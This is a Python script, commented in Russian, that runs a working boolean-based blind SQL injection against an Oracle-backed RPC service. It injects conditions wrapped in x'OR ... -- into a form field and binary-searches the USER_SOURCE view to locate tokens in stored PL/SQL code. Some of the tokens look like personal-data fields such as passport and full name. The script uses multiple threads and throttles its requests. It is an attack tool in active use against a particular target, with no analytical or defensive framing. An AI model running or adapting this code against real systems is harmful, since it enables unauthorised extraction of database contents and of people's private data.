"""Карта строки исходника: где стоят имена и кому они принадлежат.

Номер LINE в USER_SOURCE повторяется, поэтому одна и та же строка номера
принадлежит разным объектам. Поэтому позиция ищется сразу по всем строкам
с этим номером (дёшево, форма EXISTS), а принадлежность проверяется отдельно
по скалярному адресу строки — проба сравнивает подстроду именно той строки,
которая адресована токеном:

    EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=554 AND INSTR(TEXT,'TOK') BETWEEN 1 AND 199)
    SUBSTR((SELECT TEXT FROM USER_SOURCE WHERE LINE=554 AND INSTR(TEXT,'REES')!=0),52,3)='TOK'

Первая проба стоит восемь запросов (двоичный поиск), вторая — один и
отсекает позиции, принадлежащие чужим объектам.

    python3 src_line_map.py 554 REES UNP FULL_NA STATE PASP CODE YEAR FIO
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 400.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
MAXPOS = 199

# Частые символы PL/SQL: пробел, буквы, знаки.
COMMON = (
    [32] + list(range(65, 91)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 62, 43, 42, 59, 33, 10, 9] +
    list(range(48, 58)) + list(range(97, 123))
)


def payload(cond):
    return PREFIX + cond + SUFFIX


def truth(cond, attempts=2):
    value = payload(cond)
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=25)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def fits(cond):
    return len(payload(cond)) <= LIMIT


def position_any(line, token, maxpos=MAXPOS):
    """Первое вхождение токена среди всех строк с номером LINE."""
    cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(TEXT,'%s') BETWEEN %%d AND %%d)" % (line, token))
    if not fits(cond % (1, maxpos)):
        return None
    lo, hi = 1, maxpos
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if truth(cond % (1, mid)):
            hi = mid
        else:
            lo = mid + 1
    exact = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
             "INSTR(TEXT,'%s')=%d)" % (line, token, lo))
    if not fits(exact):
        return lo
    inventory.GATE.wait()
    return lo if truth(exact) else None


def verify(line, marker, token, pos):
    """Проверка, что токен стоит именно в адресованной строке."""
    inner = ("(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND "
             "INSTR(TEXT,'%s')!=0)" % (line, marker))
    cond = "SUBSTR(%s,%d,%d)='%s'" % (inner, pos, len(token), token)
    if not fits(cond):
        return None
    inventory.GATE.wait()
    return truth(cond)


def main():
    line = int(sys.argv[1])
    marker = sys.argv[2]
    tokens = sys.argv[3:]

    def one(token):
        try:
            pos = position_any(line, token)
        except Exception as exc:  # noqa: BLE001
            return token, None, 'ошибка: %s' % str(exc)[:50]
        if pos is None:
            return token, None, 'не найдено'
        try:
            ok = verify(line, marker, token, pos)
        except Exception as exc:  # noqa: BLE001
            return token, pos, 'проверка не помещается (%s)' % str(exc)[:30]
        if ok is None:
            return token, pos, 'нет проверки'
        return token, pos, 'в адресованной строке' if ok else 'чужая строка'

    out = {'line': line, 'marker': marker, 'tokens': {}}
    with ThreadPoolExecutor(max_workers=8) as pool:
        for token, pos, note in pool.map(one, tokens):
            out['tokens'][token] = {'pos': pos, 'note': note}
            print('%-12s позиция %-5s %s' % (token, pos, note), flush=True)

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'src_line_map.json')
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
